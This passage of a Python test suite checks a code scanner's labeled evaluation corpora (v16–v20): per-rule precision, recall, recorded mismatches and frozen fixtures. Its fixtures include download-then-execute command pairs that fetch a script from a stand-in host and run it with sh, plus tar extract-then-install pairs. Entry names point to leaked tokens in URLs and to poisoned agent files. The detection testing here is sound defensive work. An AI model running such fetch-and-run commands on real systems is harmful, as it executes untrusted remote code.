        readme = (Path(bg.__file__).parent / "corpus" / "v16" / "README.md").read_text(encoding="utf-8")
        self.assertTrue(readme.startswith("# Labeled evaluation corpus v16\n"))
        self.assertIn("172 entries", readme)
        self.assertIn("--evaluate-corpus corpus/v16", readme)
        self.assertIn("fifteen rules", readme)
        self.assertIn("archive_correlation", readme)
        self.assertIn("correlation", readme)
        self.assertNotIn("160 entries", readme)
        self.assertNotIn("--evaluate-corpus corpus/v15", readme)

    def shipped_corpus_v17(self):
        return str(Path(bg.__file__).parent / "corpus" / "v17")

    def test_shipped_corpus_v17_evaluates_clean(self):
        result = bg.evaluate_corpus(self.shipped_corpus_v17())
        self.assertEqual(result["schema"], "bastionglass.corpus-evaluation.v1")
        self.assertEqual(result["corpus_version"], "17")
        self.assertEqual(result["entries_evaluated"], 182)
        # v17 does not evaluate clean by design: the ten new entries
        # measure the G52 residual as documented mismatches — benign
        # final-segment ids labeled negative that fire the header-or-URL
        # rule, with the mismatch recorded rather than silently relabeled.
        # The frozen v16 manifest is untouched.
        # The eleventh mismatch is n64 (first in manifest order): the
        # frozen v12 entry documents the G29 http(s)-only scope limit
        # that G56 closes, so it now correlates — an expected mismatch,
        # not a rule error.
        self.assertEqual(len(result["mismatches"]), 11)
        self.assertEqual(result["mismatches"][0]["id"], "n64-split-ftp-remote-name")
        self.assertEqual(result["mismatches"][0]["expected"], "no_correlation")
        self.assertEqual(result["mismatches"][0]["actual"], "correlation")
        for mismatch, entry_id in zip(result["mismatches"][1:], (
                "n87-curl-url-final-segment-id-v1-sk",
                "n88-curl-url-final-segment-id-users-ghp",
                "n89-curl-url-final-segment-id-v2-query-xoxb",
                "n90-curl-file-url-final-segment-id-ghp",
                "n91-curl-url-final-segment-id-assignment-ghp",
                "n92-curl-url-final-segment-id-keyword-sk",
                "n93-curl-url-final-segment-id-detection-host-sk",
                "n94-wget-url-final-segment-id-v1-akia",
                "n95-curl-url-final-segment-id-flags-sk",
                "n96-curl-url-final-segment-id-trailing-slash-ghp")):
            self.assertEqual(mismatch["id"], entry_id)
            self.assertEqual(mismatch["expected"], [])
            self.assertEqual(mismatch["actual"],
                             ["code.credential_in_header_or_url_candidate"])
        self.assertEqual(result["overall"]["true_positives"], 80)
        self.assertEqual(result["overall"]["false_positives"], 10)
        self.assertEqual(result["overall"]["false_negatives"], 0)
        self.assertEqual(result["overall"]["precision"], 80 / 90)
        self.assertEqual(result["overall"]["recall"], 1.0)
        # Fourteen of the fifteen rules keep precision/recall 1.0; only
        # the header-or-URL rule carries the ten new false positives.
        for rule_id, metrics in result["per_rule"].items():
            with self.subTest(rule=rule_id):
                if rule_id == "code.credential_in_header_or_url_candidate":
                    self.assertEqual(metrics["precision"], 24 / 34)
                    self.assertEqual(metrics["recall"], 1.0)
                else:
                    self.assertEqual(metrics["precision"], 1.0)
                    self.assertEqual(metrics["recall"], 1.0)
        header_or_url = result["per_rule"]["code.credential_in_header_or_url_candidate"]
        self.assertEqual(header_or_url["true_positives"], 24)
        self.assertEqual(header_or_url["false_positives"], 10)
        archive = result["per_rule"]["code.archive_extract_and_execute_candidate"]
        self.assertEqual(archive["true_positives"], 5)
        # The G37 correlation carries the n64 mismatch G56 closes:
        # seven positives correlate, seven negatives do not, one
        # false positive (n64), precision 7/8, recall 1.0.
        correlation = result["correlation"]
        self.assertEqual(correlation["true_positives"], 7)
        self.assertEqual(correlation["false_positives"], 1)
        self.assertEqual(correlation["false_negatives"], 0)
        self.assertEqual(correlation["true_negatives"], 7)
        self.assertEqual(correlation["precision"], 7 / 8)
        self.assertEqual(correlation["recall"], 1.0)
        # The G43 correlation is unchanged from v16: seven positives
        # correlate, eleven negatives do not, precision/recall 1.0.
        archive_correlation = result["archive_correlation"]
        self.assertEqual(archive_correlation["true_positives"], 7)
        self.assertEqual(archive_correlation["false_positives"], 0)
        self.assertEqual(archive_correlation["false_negatives"], 0)
        self.assertEqual(archive_correlation["true_negatives"], 11)
        self.assertEqual(archive_correlation["precision"], 1.0)
        self.assertEqual(archive_correlation["recall"], 1.0)
        self.assertEqual([gap["id"] for gap in result["known_gaps"]],
                         ["x01-poisoned-agents-md", "x02-poisoned-issue", "x03-poisoned-setup"])
        self.assertIn("not production efficacy", result["corpus_limits"])
        self.assertEqual(result["security_verdict"], "not_provided")
        self.assertNotIn("X" * 32, json.dumps(result))
        # v17 is a strict superset of frozen v16: the first 172 entries
        # and every v16 fixture file are byte-identical to v16.
        v16_manifest = json.loads((Path(bg.__file__).parent / "corpus" / "v16" / "manifest.json").read_text(encoding="utf-8"))
        v17_manifest = json.loads((Path(bg.__file__).parent / "corpus" / "v17" / "manifest.json").read_text(encoding="utf-8"))
        self.assertEqual(v17_manifest["entries"][:172], v16_manifest["entries"])
        for fixture in (Path(bg.__file__).parent / "corpus" / "v16" / "fixtures").iterdir():
            self.assertEqual(
                (Path(bg.__file__).parent / "corpus" / "v17" / "fixtures" / fixture.name).read_bytes(),
                fixture.read_bytes(), fixture.name)
        # The ten new labels: n87-n96 are negatives that fire exactly
        # the header-or-URL rule; n90 is the p51 identity string.
        manifest = v17_manifest
        for entry_id in ("n87-curl-url-final-segment-id-v1-sk",
                         "n88-curl-url-final-segment-id-users-ghp",
                         "n89-curl-url-final-segment-id-v2-query-xoxb",
                         "n90-curl-file-url-final-segment-id-ghp",
                         "n91-curl-url-final-segment-id-assignment-ghp",
                         "n92-curl-url-final-segment-id-keyword-sk",
                         "n93-curl-url-final-segment-id-detection-host-sk",
                         "n94-wget-url-final-segment-id-v1-akia",
                         "n95-curl-url-final-segment-id-flags-sk",
                         "n96-curl-url-final-segment-id-trailing-slash-ghp"):
            entry = [e for e in manifest["entries"] if e["id"] == entry_id][0]
            self.assertEqual(entry["expected_outcome"], "rules")
            self.assertEqual(entry["expected_rules"], [])
            self.assertEqual(entry["category"], "negative")
        n90 = [e for e in manifest["entries"] if e["id"] == "n90-curl-file-url-final-segment-id-ghp"][0]
        self.assertIn("p51", n90["note"])
        # The manifest cap moved for this corpus: the frozen v16 manifest
        # is 65,063 bytes, so the 69,662-byte v17 manifest needs the
        # 128 KiB bound (G54); the shipped corpus reads under it.
        self.assertLessEqual((Path(bg.__file__).parent / "corpus" / "v17" / "manifest.json").stat().st_size,
                             bg.MAX_CORPUS_MANIFEST_BYTES)

    def test_corpus_v17_schema_accepted(self):
        path = self.write_corpus(
            [self.entry("ok", "safe.py", "negative", [], "rules")],
            {"safe.py": "print('synthetic')\n"},
            schema="bastionglass.corpus.v17", version="17")
        result = bg.evaluate_corpus(path)
        self.assertEqual(result["corpus_version"], "17")
        self.assertEqual(result["mismatches"], [])
        self.assertNotIn("correlation", result)
        self.assertNotIn("archive_correlation", result)
        # A multi-file entry naming the archive correlation is accepted
        # in a v17 manifest, and measured under archive_correlation.
        path = self.write_corpus(
            [self.multifile_entry("pair", ["a.sh", "b.sh"], "positive", "correlation", correlation="archive_extract_execute")],
            {"a.sh": "tar -xzf tool.tar.gz\n",
             "b.sh": "sh tool/install.sh\n"},
            schema="bastionglass.corpus.v17", version="17")
        result = bg.evaluate_corpus(path)
        self.assertEqual(result["corpus_version"], "17")
        self.assertEqual(result["mismatches"], [])
        self.assertNotIn("correlation", result)
        self.assertEqual(result["archive_correlation"]["true_positives"], 1)
        self.assertEqual(result["archive_correlation"]["precision"], 1.0)
        self.assertEqual(result["archive_correlation"]["recall"], 1.0)
        # A multi-file entry without the key still measures the G37
        # correlation, as in v12/v13/v14/v15/v16.
        path = self.write_corpus(
            [self.multifile_entry("pair", ["a.sh", "b.sh"], "positive", "correlation")],
            {"a.sh": "curl -o setup.sh https://example.invalid/setup.sh\n",
             "b.sh": "sh setup.sh\n"},
            schema="bastionglass.corpus.v17", version="17")
        result = bg.evaluate_corpus(path)
        self.assertEqual(result["corpus_version"], "17")
        self.assertEqual(result["mismatches"], [])
        self.assertEqual(result["correlation"]["true_positives"], 1)
        self.assertNotIn("archive_correlation", result)
        # ... and the key may name the G37 correlation explicitly.
        path = self.write_corpus(
            [self.multifile_entry("pair", ["a.sh", "b.sh"], "positive", "correlation", correlation="download_execute")],
            {"a.sh": "curl -o setup.sh https://example.invalid/setup.sh\n",
             "b.sh": "sh setup.sh\n"},
            schema="bastionglass.corpus.v17", version="17")
        result = bg.evaluate_corpus(path)
        self.assertEqual(result["correlation"]["true_positives"], 1)
        self.assertNotIn("archive_correlation", result)

    def test_corpus_v17_schema_version_mismatch_rejected(self):
        good_entry = self.entry("ok", "safe.py", "negative", [], "rules")
        cases = {
            "v17 schema with v16 version": json.dumps({"schema": "bastionglass.corpus.v17", "version": "16", "entries": [good_entry]}).encode(),
            "v17 schema with v18 version": json.dumps({"schema": "bastionglass.corpus.v17", "version": "18", "entries": [good_entry]}).encode(),
            "v21 schema": json.dumps({"schema": "bastionglass.corpus.v21", "version": "21", "entries": [good_entry]}).encode(),
        }
        for label, raw in cases.items():
            with self.subTest(label=label):
                path = self.write_corpus([], {"safe.py": "print('synthetic')\n"}, raw_manifest=raw)
                with self.assertRaisesRegex(bg.BoundaryError, "invalid_corpus"):
                    bg.evaluate_corpus(path)

    def test_corpus_v17_readme_matches_version(self):
        # The v17 README is pinned the same way the v16 one was (G51):
        # heading, entry count, command and rule count must match the
        # version, so a stale copy cannot repeat the v7 README error.
        readme = (Path(bg.__file__).parent / "corpus" / "v17" / "README.md").read_text(encoding="utf-8")
        self.assertTrue(readme.startswith("# Labeled evaluation corpus v17\n"))
        self.assertIn("182 entries", readme)
        self.assertIn("--evaluate-corpus corpus/v17", readme)
        self.assertIn("fifteen rules", readme)
        self.assertIn("archive_correlation", readme)
        self.assertIn("correlation", readme)
        self.assertIn("128 KiB manifest", readme)
        self.assertNotIn("172 entries", readme)
        self.assertNotIn("--evaluate-corpus corpus/v16", readme)

    def shipped_corpus_v18(self):
        return str(Path(bg.__file__).parent / "corpus" / "v18")

    def test_shipped_corpus_v18_evaluates_clean(self):
        result = bg.evaluate_corpus(self.shipped_corpus_v18())
        self.assertEqual(result["schema"], "bastionglass.corpus-evaluation.v1")
        self.assertEqual(result["corpus_version"], "18")
        self.assertEqual(result["entries_evaluated"], 192)
        # v18 does not evaluate clean by design: the ten mismatches are
        # the G52 residual carried from v17 — benign final-segment ids
        # labeled negative that fire the header-or-URL rule, with the
        # mismatch recorded rather than silently relabeled. The n64
        # mismatch is gone: v18 re-measures it with a revised label,
        # so the G37 correlation now has no false positive.
        self.assertEqual(len(result["mismatches"]), 10)
        for mismatch, entry_id in zip(result["mismatches"], (
                "n87-curl-url-final-segment-id-v1-sk",
                "n88-curl-url-final-segment-id-users-ghp",
                "n89-curl-url-final-segment-id-v2-query-xoxb",
                "n90-curl-file-url-final-segment-id-ghp",
                "n91-curl-url-final-segment-id-assignment-ghp",
                "n92-curl-url-final-segment-id-keyword-sk",
                "n93-curl-url-final-segment-id-detection-host-sk",
                "n94-wget-url-final-segment-id-v1-akia",
                "n95-curl-url-final-segment-id-flags-sk",
                "n96-curl-url-final-segment-id-trailing-slash-ghp")):
            self.assertEqual(mismatch["id"], entry_id)
            self.assertEqual(mismatch["expected"], [])
            self.assertEqual(mismatch["actual"],
                             ["code.credential_in_header_or_url_candidate"])
        self.assertEqual(result["overall"]["true_positives"], 85)
        self.assertEqual(result["overall"]["false_positives"], 10)
        self.assertEqual(result["overall"]["false_negatives"], 0)
        self.assertEqual(result["overall"]["precision"], 85 / 95)
        self.assertEqual(result["overall"]["recall"], 1.0)
        # Fourteen of the fifteen rules keep precision/recall 1.0; only
        # the header-or-URL rule carries the ten false positives.
        for rule_id, metrics in result["per_rule"].items():
            with self.subTest(rule=rule_id):
                if rule_id == "code.credential_in_header_or_url_candidate":
                    self.assertEqual(metrics["precision"], 24 / 34)
                    self.assertEqual(metrics["recall"], 1.0)
                else:
                    self.assertEqual(metrics["precision"], 1.0)
                    self.assertEqual(metrics["recall"], 1.0)
        header_or_url = result["per_rule"]["code.credential_in_header_or_url_candidate"]
        self.assertEqual(header_or_url["true_positives"], 24)
        self.assertEqual(header_or_url["false_positives"], 10)
        # The remote-name rule gains the five new G56 positives:
        # p40-p44 plus the revised n35 label plus p83-p87 is TP 11.
        remote_name = result["per_rule"]["code.split_download_and_execute_remote_name_candidate"]
        self.assertEqual(remote_name["true_positives"], 11)
        self.assertEqual(remote_name["false_positives"], 0)
        archive = result["per_rule"]["code.archive_extract_and_execute_candidate"]
        self.assertEqual(archive["true_positives"], 5)
        # The G37 correlation re-measures n64 with a revised label:
        # seven positives plus n64 correlate, seven negatives do not,
        # precision/recall 1.0.
        correlation = result["correlation"]
        self.assertEqual(correlation["true_positives"], 8)
        self.assertEqual(correlation["false_positives"], 0)
        self.assertEqual(correlation["false_negatives"], 0)
        self.assertEqual(correlation["true_negatives"], 7)
        self.assertEqual(correlation["precision"], 1.0)
        self.assertEqual(correlation["recall"], 1.0)
        # The G43 correlation is unchanged from v17: seven positives
        # correlate, eleven negatives do not, precision/recall 1.0.
        archive_correlation = result["archive_correlation"]
        self.assertEqual(archive_correlation["true_positives"], 7)
        self.assertEqual(archive_correlation["false_positives"], 0)
        self.assertEqual(archive_correlation["false_negatives"], 0)
        self.assertEqual(archive_correlation["true_negatives"], 11)
        self.assertEqual(archive_correlation["precision"], 1.0)
        self.assertEqual(archive_correlation["recall"], 1.0)
        self.assertEqual([gap["id"] for gap in result["known_gaps"]],
                         ["x01-poisoned-agents-md", "x02-poisoned-issue", "x03-poisoned-setup"])
        self.assertIn("not production efficacy", result["corpus_limits"])
        self.assertEqual(result["security_verdict"], "not_provided")
        self.assertNotIn("X" * 32, json.dumps(result))
        # v18 is a strict superset of frozen v17: the first 182 entries
        # match v17 except the n64 revision, and every v17 fixture file
        # is byte-identical to v17.
        v17_manifest = json.loads((Path(bg.__file__).parent / "corpus" / "v17" / "manifest.json").read_text(encoding="utf-8"))
        v18_manifest = json.loads((Path(bg.__file__).parent / "corpus" / "v18" / "manifest.json").read_text(encoding="utf-8"))
        v17_by_id = {e["id"]: e for e in v17_manifest["entries"]}
        v18_prefix = {e["id"]: e for e in v18_manifest["entries"][:182]}
        self.assertEqual(set(v18_prefix), set(v17_by_id))
        for entry_id, v17_entry in v17_by_id.items():
            if entry_id == "n64-split-ftp-remote-name":
                continue
            self.assertEqual(v18_prefix[entry_id], v17_entry, entry_id)
        n64 = v18_prefix["n64-split-ftp-remote-name"]
        self.assertEqual(n64["expected_outcome"], "correlation")
        self.assertEqual(n64["category"], "negative")
        self.assertIn("G56", n64["note"])
        self.assertIn("frozen v17 manifest is untouched", n64["note"])
        for fixture in (Path(bg.__file__).parent / "corpus" / "v17" / "fixtures").iterdir():
            self.assertEqual(
                (Path(bg.__file__).parent / "corpus" / "v18" / "fixtures" / fixture.name).read_bytes(),
                fixture.read_bytes(), fixture.name)
        # The ten new labels: p83-p87 are positives firing exactly the
        # remote-name rule; n97-n101 are negatives firing nothing.
        manifest = v18_manifest
        for entry_id in ("p83-curl-ftp-remote-name-sh-run",
                         "p84-curl-file-remote-name-bash-run",
                         "p85-wget-dict-remote-name-sh-run",
                         "p86-curl-s3-remote-name-sh-run",
                         "p87-curl-ftp-uppercase-remote-name-sh-run"):
            entry = [e for e in manifest["entries"] if e["id"] == entry_id][0]
            self.assertEqual(entry["expected_outcome"], "rules")
            self.assertEqual(entry["expected_rules"],
                             ["code.split_download_and_execute_remote_name_candidate"])
            self.assertEqual(entry["category"], "positive")
        for entry_id in ("n97-curl-one-char-scheme-remote-name",
                         "n98-curl-ftp-remote-name-host-only",
                         "n99-curl-ftp-remote-name-trailing-slash",
                         "n100-curl-ftp-remote-name-url-encoded",
                         "n101-curl-ftp-remote-name-inspect-only"):
            entry = [e for e in manifest["entries"] if e["id"] == entry_id][0]
            self.assertEqual(entry["expected_outcome"], "rules")
            self.assertEqual(entry["expected_rules"], [])
            self.assertEqual(entry["category"], "negative")
        # The shipped v18 manifest reads under the 128 KiB bound.
        self.assertLessEqual((Path(bg.__file__).parent / "corpus" / "v18" / "manifest.json").stat().st_size,
                             bg.MAX_CORPUS_MANIFEST_BYTES)

    def test_corpus_v18_schema_accepted(self):
        path = self.write_corpus(
            [self.entry("ok", "safe.py", "negative", [], "rules")],
            {"safe.py": "print('synthetic')\n"},
            schema="bastionglass.corpus.v18", version="18")
        result = bg.evaluate_corpus(path)
        self.assertEqual(result["corpus_version"], "18")
        self.assertEqual(result["mismatches"], [])
        self.assertNotIn("correlation", result)
        self.assertNotIn("archive_correlation", result)
        # A multi-file entry naming the archive correlation is accepted
        # in a v18 manifest, and measured under archive_correlation.
        path = self.write_corpus(
            [self.multifile_entry("pair", ["a.sh", "b.sh"], "positive", "correlation", correlation="archive_extract_execute")],
            {"a.sh": "tar -xzf tool.tar.gz\n",
             "b.sh": "sh tool/install.sh\n"},
            schema="bastionglass.corpus.v18", version="18")
        result = bg.evaluate_corpus(path)
        self.assertEqual(result["corpus_version"], "18")
        self.assertEqual(result["mismatches"], [])
        self.assertNotIn("correlation", result)
        self.assertEqual(result["archive_correlation"]["true_positives"], 1)
        self.assertEqual(result["archive_correlation"]["precision"], 1.0)
        self.assertEqual(result["archive_correlation"]["recall"], 1.0)
        # A multi-file entry without the key still measures the G37
        # correlation, as in v12/v13/v14/v15/v16/v17.
        path = self.write_corpus(
            [self.multifile_entry("pair", ["a.sh", "b.sh"], "positive", "correlation")],
            {"a.sh": "curl -O ftp://example.invalid/setup.sh\n",
             "b.sh": "sh setup.sh\n"},
            schema="bastionglass.corpus.v18", version="18")
        result = bg.evaluate_corpus(path)
        self.assertEqual(result["corpus_version"], "18")
        self.assertEqual(result["mismatches"], [])
        self.assertEqual(result["correlation"]["true_positives"], 1)
        self.assertNotIn("archive_correlation", result)
        # ... and the key may name the G37 correlation explicitly.
        path = self.write_corpus(
            [self.multifile_entry("pair", ["a.sh", "b.sh"], "positive", "correlation", correlation="download_execute")],
            {"a.sh": "curl -O ftp://example.invalid/setup.sh\n",
             "b.sh": "sh setup.sh\n"},
            schema="bastionglass.corpus.v18", version="18")
        result = bg.evaluate_corpus(path)
        self.assertEqual(result["correlation"]["true_positives"], 1)
        self.assertNotIn("archive_correlation", result)

    def test_corpus_v18_schema_version_mismatch_rejected(self):
        good_entry = self.entry("ok", "safe.py", "negative", [], "rules")
        cases = {
            "v18 schema with v17 version": json.dumps({"schema": "bastionglass.corpus.v18", "version": "17", "entries": [good_entry]}).encode(),
            "v18 schema with v19 version": json.dumps({"schema": "bastionglass.corpus.v18", "version": "19", "entries": [good_entry]}).encode(),
            "v21 schema": json.dumps({"schema": "bastionglass.corpus.v21", "version": "21", "entries": [good_entry]}).encode(),
        }
        for label, raw in cases.items():
            with self.subTest(label=label):
                path = self.write_corpus([], {"safe.py": "print('synthetic')\n"}, raw_manifest=raw)
                with self.assertRaisesRegex(bg.BoundaryError, "invalid_corpus"):
                    bg.evaluate_corpus(path)

    def test_corpus_v18_readme_matches_version(self):
        # The v18 README is pinned the same way the v17 one was (G54):
        # heading, entry count, command and rule count must match the
        # version, so a stale copy cannot repeat the v7 README error.
        readme = (Path(bg.__file__).parent / "corpus" / "v18" / "README.md").read_text(encoding="utf-8")
        self.assertTrue(readme.startswith("# Labeled evaluation corpus v18\n"))
        self.assertIn("192 entries", readme)
        self.assertIn("--evaluate-corpus corpus/v18", readme)
        self.assertIn("fifteen rules", readme)
        self.assertIn("archive_correlation", readme)
        self.assertIn("correlation", readme)
        self.assertIn("128 KiB manifest", readme)
        self.assertNotIn("182 entries", readme)
        self.assertNotIn("--evaluate-corpus corpus/v17", readme)

    def test_shipped_corpus_v19_evaluates_clean(self):
        corpus = Path(bg.__file__).parent / "corpus"
        manifest_path = corpus / "v19" / "manifest.json"
        v19 = json.loads(manifest_path.read_text(encoding="utf-8"))
        v18 = json.loads((corpus / "v18" / "manifest.json").read_text(encoding="utf-8"))
        self.assertEqual(v19["entries"][:192], v18["entries"])
        for fixture in (corpus / "v18" / "fixtures").iterdir():
            self.assertEqual((corpus / "v19" / "fixtures" / fixture.name).read_bytes(),
                             fixture.read_bytes(), fixture.name)
        self.assertLessEqual(manifest_path.stat().st_size, bg.MAX_CORPUS_MANIFEST_BYTES)

        explicit = "code.split_download_and_execute_candidate"
        remote = "code.split_download_and_execute_remote_name_candidate"
        archive = "code.archive_extract_and_execute_candidate"
        header = "code.credential_in_header_or_url_candidate"
        positive_ids = (
            "p88-curl-explicit-output-source-run",
            "p89-curl-explicit-output-dot-run",
            "p90-curl-remote-name-source-run",
            "p91-wget-remote-name-dot-run",
            "p92-curl-explicit-output-and-source-run",
            "p93-curl-explicit-output-source-dot-slash-run",
            "p94-curl-explicit-output-tmp-source-run",
            "p95-curl-explicit-output-source-tab-run",
            "p96-curl-explicit-output-source-eof",
            "p97-curl-explicit-output-echo-source-run",
            "p98-tar-extract-source-install",
            "p99-tar-extract-dot-install",
            "p100-tar-extract-c-dir-source-install",
            "p101-split-explicit-download-source",
            "p102-archive-extract-source",
        )
        negative_ids = (
            "n102-curl-unrelated-download-source-bashrc",
            "n103-curl-unrelated-download-dot-profile",
            "n104-source-config-env",
            "n105-dot-user-profile",
            "n106-curl-explicit-output-source-other",
            "n107-source-setup-no-download",
            "n108-tar-extract-jq-filter",
            "n109-curl-explicit-output-echo-dot",
            "n110-curl-explicit-output-source-comment",
            "n111-curl-explicit-output-source-quoted",
            "n112-curl-explicit-output-sudo-source",
            "n113-curl-explicit-output-sh-c-source",
            "n114-curl-explicit-output-source-suffixed",
            "n115-split-explicit-download-source-bashrc",
            "n116-split-download-and-source-same-file",
        )
        positive_rules = [explicit] * 2 + [remote] * 2 + [explicit] * 6 + [archive] * 3
        new_entries = v19["entries"][192:]
        self.assertEqual([entry["id"] for entry in new_entries],
                         list(positive_ids + negative_ids))
        for entry, rule in zip(new_entries[:13], positive_rules):
            self.assertEqual(entry["category"], "positive", entry["id"])
            self.assertEqual(entry["expected_outcome"], "rules", entry["id"])
            self.assertEqual(entry["expected_rules"], [rule], entry["id"])
        for entry in new_entries[15:28]:
            self.assertEqual(entry["category"], "negative", entry["id"])
            self.assertEqual(entry["expected_outcome"], "rules", entry["id"])
            self.assertEqual(entry["expected_rules"], [], entry["id"])
        for index, category, outcome, kind in (
                (13, "positive", "correlation", None),
                (14, "positive", "correlation", "archive_extract_execute"),
                (28, "negative", "no_correlation", None),
                (29, "negative", "no_correlation", None)):
            entry = new_entries[index]
            self.assertEqual(entry["category"], category, entry["id"])
            self.assertEqual(entry["expected_outcome"], outcome, entry["id"])
            self.assertEqual(entry["expected_rules"], [], entry["id"])
            self.assertEqual(entry.get("correlation"), kind, entry["id"])

        result = bg.evaluate_corpus(str(corpus / "v19"))
        self.assertEqual(result["schema"], "bastionglass.corpus-evaluation.v1")
        self.assertEqual(result["corpus_version"], "19")
        self.assertEqual(result["entries_evaluated"], 222)
        # Only the G52 header-or-URL residual remains.
        header_ids = (
            "n87-curl-url-final-segment-id-v1-sk",
            "n88-curl-url-final-segment-id-users-ghp",
            "n89-curl-url-final-segment-id-v2-query-xoxb",
            "n90-curl-file-url-final-segment-id-ghp",
            "n91-curl-url-final-segment-id-assignment-ghp",
            "n92-curl-url-final-segment-id-keyword-sk",
            "n93-curl-url-final-segment-id-detection-host-sk",
            "n94-wget-url-final-segment-id-v1-akia",
            "n95-curl-url-final-segment-id-flags-sk",
            "n96-curl-url-final-segment-id-trailing-slash-ghp",
        )
        expected_mismatches = [(entry_id, [], [header]) for entry_id in header_ids]
        self.assertEqual([(m["id"], m["expected"], m["actual"]) for m in result["mismatches"]],
                         expected_mismatches)
        for key, expected in (("true_positives", 98), ("false_positives", 10),
                              ("false_negatives", 0), ("precision", 98 / 108),
                              ("recall", 1.0)):
            self.assertEqual(result["overall"][key], expected, key)

        special_rules = {
            explicit: (15, 0, 0, 1.0, 1.0),
            remote: (13, 0, 0, 1.0, 1.0),
            archive: (8, 0, 0, 1.0, 1.0),
            header: (24, 10, 0, 24 / 34, 1.0),
        }
        self.assertEqual(len(result["per_rule"]), 15)
        self.assertLessEqual(special_rules.keys(), result["per_rule"].keys())
        for rule, metrics in result["per_rule"].items():
            with self.subTest(rule=rule):
                if rule in special_rules:
                    keys = ("true_positives", "false_positives", "false_negatives",
                            "precision", "recall")
                    self.assertEqual(tuple(metrics[key] for key in keys), special_rules[rule])
                else:
                    self.assertEqual(metrics["precision"], 1.0)
                    self.assertEqual(metrics["recall"], 1.0)
        for key, tp, tn in (("correlation", 9, 9), ("archive_correlation", 8, 11)):
            self.assertEqual(result[key], {
                "true_positives": tp, "false_positives": 0, "false_negatives": 0,
                "true_negatives": tn, "precision": 1.0, "recall": 1.0,
            })
        self.assertEqual([gap["id"] for gap in result["known_gaps"]],
                         ["x01-poisoned-agents-md", "x02-poisoned-issue", "x03-poisoned-setup"])
        self.assertIn("not production efficacy", result["corpus_limits"])
        self.assertEqual(result["security_verdict"], "not_provided")
        self.assertNotIn("X" * 32, json.dumps(result))

    def test_corpus_v19_schema_accepted(self):
        path = self.write_corpus(
            [self.entry("ok", "safe.py", "negative", [], "rules")],
            {"safe.py": "print('synthetic')\n"},
            schema="bastionglass.corpus.v19", version="19")
        result = bg.evaluate_corpus(path)
        self.assertEqual(result["corpus_version"], "19")
        self.assertEqual(result["mismatches"], [])
        self.assertNotIn("correlation", result)
        self.assertNotIn("archive_correlation", result)
        # A multi-file entry naming the archive correlation is accepted
        # in a v19 manifest, and measured under archive_correlation.
        path = self.write_corpus(
            [self.multifile_entry("pair", ["a.sh", "b.sh"], "positive", "correlation", correlation="archive_extract_execute")],
            {"a.sh": "tar -xzf tool.tar.gz\n",
             "b.sh": "sh tool/install.sh\n"},
            schema="bastionglass.corpus.v19", version="19")
        result = bg.evaluate_corpus(path)
        self.assertEqual(result["corpus_version"], "19")
        self.assertEqual(result["mismatches"], [])
        self.assertNotIn("correlation", result)
        self.assertEqual(result["archive_correlation"]["true_positives"], 1)
        self.assertEqual(result["archive_correlation"]["precision"], 1.0)
        self.assertEqual(result["archive_correlation"]["recall"], 1.0)
        # A multi-file entry without the key still measures the G37
        # correlation, as in v12/v13/v14/v15/v16/v17/v18.
        path = self.write_corpus(
            [self.multifile_entry("pair", ["a.sh", "b.sh"], "positive", "correlation")],
            {"a.sh": "curl -O ftp://example.invalid/setup.sh\n",
             "b.sh": "sh setup.sh\n"},
            schema="bastionglass.corpus.v19", version="19")
        result = bg.evaluate_corpus(path)
        self.assertEqual(result["corpus_version"], "19")
        self.assertEqual(result["mismatches"], [])
        self.assertEqual(result["correlation"]["true_positives"], 1)
        self.assertNotIn("archive_correlation", result)
        # ... and the key may name the G37 correlation explicitly.
        path = self.write_corpus(
            [self.multifile_entry("pair", ["a.sh", "b.sh"], "positive", "correlation", correlation="download_execute")],
            {"a.sh": "curl -O ftp://example.invalid/setup.sh\n",
             "b.sh": "sh setup.sh\n"},
            schema="bastionglass.corpus.v19", version="19")
        result = bg.evaluate_corpus(path)
        self.assertEqual(result["correlation"]["true_positives"], 1)
        self.assertNotIn("archive_correlation", result)

    def test_corpus_v19_and_v20_schema_version_mismatch_rejected(self):
        good_entry = self.entry("ok", "safe.py", "negative", [], "rules")
        cases = {
            "v19 schema with v18 version": json.dumps({"schema": "bastionglass.corpus.v19", "version": "18", "entries": [good_entry]}).encode(),
            "v19 schema with v20 version": json.dumps({"schema": "bastionglass.corpus.v19", "version": "20", "entries": [good_entry]}).encode(),
            "v20 schema with v19 version": json.dumps({"schema": "bastionglass.corpus.v20", "version": "19", "entries": [good_entry]}).encode(),
            "v20 schema with v21 version": json.dumps({"schema": "bastionglass.corpus.v20", "version": "21", "entries": [good_entry]}).encode(),
            "v21 schema": json.dumps({"schema": "bastionglass.corpus.v21", "version": "21", "entries": [good_entry]}).encode(),
        }
        for label, raw in cases.items():
            with self.subTest(label=label):
                path = self.write_corpus([], {"safe.py": "print('synthetic')\n"}, raw_manifest=raw)
                with self.assertRaisesRegex(bg.BoundaryError, "invalid_corpus"):
                    bg.evaluate_corpus(path)

    def test_corpus_v19_readme_matches_version(self):
        # The v19 README is pinned the same way the v18 one was (G57):
        # heading, entry count, command and rule count must match the
        # version, so a stale copy cannot repeat the v7 README error.
        readme = (Path(bg.__file__).parent / "corpus" / "v19" / "README.md").read_text(encoding="utf-8")
        self.assertTrue(readme.startswith("# Labeled evaluation corpus v19\n"))
        self.assertIn("222 entries", readme)
        self.assertIn("--evaluate-corpus corpus/v19", readme)
        self.assertIn("fifteen rules", readme)
        self.assertIn("archive_correlation", readme)
        self.assertIn("correlation", readme)
        self.assertIn("128 KiB manifest", readme)
        self.assertNotIn("192 entries", readme)
        self.assertNotIn("--evaluate-corpus corpus/v18", readme)

    def test_shipped_corpus_v20_preserves_frozen_v19(self):
        corpus = Path(bg.__file__).parent / "corpus"
        old, new = corpus / "v19", corpus / "v20"
        old_entries = json.loads((old / "manifest.json").read_bytes())["entries"]
        new_entries = json.loads((new / "manifest.json").read_bytes())["entries"]
        self.assertEqual(len(new_entries), 249)
        self.assertEqual(new_entries[:len(old_entries)], old_entries)
        frozen_files = [path for path in (old / "fixtures").rglob("*") if path.is_file()]
        self.assertEqual(len(frozen_files), 261)
        for path in frozen_files:
            with self.subTest(fixture=path.name):
                self.assertEqual((new / path.relative_to(old)).read_bytes(), path.read_bytes())

    def test_shipped_corpus_v20_matches_and_measures_residuals(self):
        path = Path(bg.__file__).parent / "corpus" / "v20"
        result = bg.evaluate_corpus(str(path))
        self.assertEqual(result["corpus_version"], "20")
        self.assertEqual(result["entries_evaluated"], 249)
        self.assertEqual([item["id"].split("-", 1)[0] for item in result["mismatches"]], [
            *(f"n{i}" for i in range(87, 97)),
            "n127", "n128", "n129", "p115", "p116",
        ])
        self.assertEqual(result["overall"]["precision"], 106 / 119)
